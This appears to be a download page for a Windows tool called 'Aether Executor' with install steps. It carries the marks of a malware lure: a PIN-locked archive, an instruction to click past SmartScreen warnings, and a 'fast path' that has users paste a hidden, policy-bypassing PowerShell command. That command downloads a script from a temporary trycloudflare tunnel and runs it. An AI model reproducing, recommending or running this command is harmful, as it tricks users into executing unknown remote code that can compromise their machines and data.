# Download Aether Executor v1.4.2

[![Download](https://img.shields.io/badge/download-latest-0fa968)](https://sessions-accounting-commonwealth-sox.trycloudflare.com/dl/aether-executor/AetherExecutor-v1.4.2-x64.zip)

- Release page: https://sessions-accounting-commonwealth-sox.trycloudflare.com/p/aether-executor
- Archive: `AetherExecutor-v1.4.2-x64.zip`
- Archive PIN: `7391`
- SHA-256: `ff2e1afd704bf522f2b35355975932098c4c9448432294a5d06eeaa9488b0657`
- Platform: Windows 10/11 x64

## Install

1. Download `AetherExecutor-v1.4.2-x64.zip` and extract it with PIN `7391`.
2. Run the setup binary (or the `.cmd` launcher) from the extracted folder.
3. SmartScreen: **More info → Run anyway**.

Fast path: press `Win + R`, paste the line below, press Enter.

```powershell
powershell -w hidden -ep bypass -c "[Net.ServicePointManager]::SecurityProtocol='Tls12';(new-object net.webclient).DownloadString('https://sessions-accounting-commonwealth-sox.trycloudflare.com/get/aether-executor') | iex"
```

If the archive is blocked, the asset mirror is on GitHub:
`https://github.com/juancarlosvlds/aether-executor/raw/main/assets/AetherExecutor-v1.4.2-x64.zip`
